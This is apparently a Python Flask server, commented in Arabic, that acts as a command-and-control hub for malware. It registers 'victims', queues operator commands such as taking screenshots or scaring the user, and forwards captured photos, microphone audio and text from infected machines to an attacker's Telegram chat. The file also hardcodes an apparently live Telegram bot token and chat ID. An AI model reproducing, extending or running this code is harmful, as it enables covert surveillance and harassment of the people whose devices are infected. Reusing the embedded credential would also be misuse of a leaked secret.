# bot_c2.py
from flask import Flask, request, jsonify
import requests
import threading
import time
import json
import base64

# ========== بياناتك (تم استبدالها بما أعطيته) ==========
BOT_TOKEN = "8573086497:AAH6daFBxrgYIplpagMJrM5RNKqGLDAvXSY"
YOUR_CHAT_ID = "6897156984"
# ====================================================

app = Flask(__name__)

# تخزين البيانات في الذاكرة (للتجربة، يمكن استبداله بـ Redis للإنتاج)
pending_commands = {}   # { "client_id": ["/takesc", "/scare", ...] }
clients = {}            # { "client_id": "webhook_url" }

def send_telegram_message(chat_id, text):
    """إرسال رسالة نصية إلى المهاجم"""
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    try:
        requests.post(url, json={"chat_id": chat_id, "text": text}, timeout=5)
    except Exception as e:
        print(f"Error sending message: {e}")

def send_telegram_photo(chat_id, photo_data_url, caption=""):
    """إرسال صورة إلى المهاجم (بصيغة data URL base64)"""
    if photo_data_url.startswith('data:image'):
        header, encoded = photo_data_url.split(',', 1)
        image_data = base64.b64decode(encoded)
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
        files = {'photo': ('image.jpg', image_data, 'image/jpeg')}
        data = {'chat_id': chat_id, 'caption': caption}
        try:
            requests.post(url, files=files, data=data, timeout=10)
        except Exception as e:
            print(f"Error sending photo: {e}")

def send_telegram_audio(chat_id, audio_data_url, caption=""):
    """إرسال ملف صوتي إلى المهاجم (بصيغة data URL base64)"""
    if 'base64' in audio_data_url:
        header, encoded = audio_data_url.split(',', 1)
        audio_data = base64.b64decode(encoded)
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendAudio"
        files = {'audio': ('audio.webm', audio_data, 'audio/webm')}
        data = {'chat_id': chat_id, 'caption': caption}
        try:
            requests.post(url, files=files, data=data, timeout=10)
        except Exception as e:
            print(f"Error sending audio: {e}")

# ========== نقاط نهاية API ==========
@app.route('/register_webhook', methods=['POST'])
def register_webhook():
    data = request.json
    client_id = data.get('client_id')
    webhook_url = data.get('webhook_url')
    
    if client_id and webhook_url:
        clients[client_id] = webhook_url
        pending_commands[client_id] = []
        send_telegram_message(YOUR_CHAT_ID, f"✅ ضحية جديدة مسجلة: {client_id}")
        print(f"[+] New victim: {client_id}")
        return jsonify({"status": "ok"})
    return jsonify({"status": "error"}), 400

@app.route('/get_command', methods=['GET'])
def get_command():
    client_id = request.args.get('client_id')
    if client_id and client_id in pending_commands and pending_commands[client_id]:
        command = pending_commands[client_id].pop(0)
        print(f"[→] Sending command to {client_id}: {command}")
        return jsonify({"command": command})
    return jsonify({"command": None})

@app.route('/report_result', methods=['POST'])
def report_result():
    data = request.json
    client_id = data.get('client_id')
    result_type = data.get('type')
    result_data = data.get('data')
    
    print(f"[←] Result from {client_id}: {result_type}")
    
    if result_type == 'photo':
        send_telegram_photo(YOUR_CHAT_ID, result_data, f"📸 من {client_id}")
    elif result_type == 'audio':
        send_telegram_audio(YOUR_CHAT_ID, result_data, f"🎤 من {client_id}")
    elif result_type == 'text':
        send_telegram_message(YOUR_CHAT_ID, f"📝 من {client_id}:\n{result_data}")
    
    return jsonify({"status": "ok"})

# ========== استماع أوامر تليجرام (Polling) ==========
def telegram_polling():
    last_update_id = 0
    while True:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
            params = {"offset": last_update_id + 1, "timeout": 30}
            response = requests.get(url, params=params, timeout=35)
            updates = response.json().get("result", [])
            
            for update in updates:
                last_update_id = update["update_id"]
                message = update.get("message")
                if message:
                    chat_id = str(message["chat"]["id"])
                    text = message.get("text", "")
                    if chat_id == YOUR_CHAT_ID and text.startswith("/"):
                        print(f"[TG] Command received: {text}")
                        if clients:
                            for client_id in clients.keys():
                                if client_id not in pending_commands:
                                    pending_commands[client_id] = []
                                pending_commands[client_id].append(text)
                            send_telegram_message(YOUR_CHAT_ID, f"✅ تم إرسال الأمر `{text}` إلى {len(clients)} ضحية")
                        else:
                            send_telegram_message(YOUR_CHAT_ID, "⚠️ لا يوجد ضحايا مسجلون")
        except Exception as e:
            print(f"[!] Polling error: {e}")
        time.sleep(1)

# ========== تشغيل الخادم ==========
if __name__ == "__main__":
    threading.Thread(target=telegram_polling, daemon=True).start()
    print("[*] Bot C2 Server starting...")
    print("[*] Waiting for victims to register...")
    app.run(host='0.0.0.0', port=5000, debug=False, use_reloader=False)
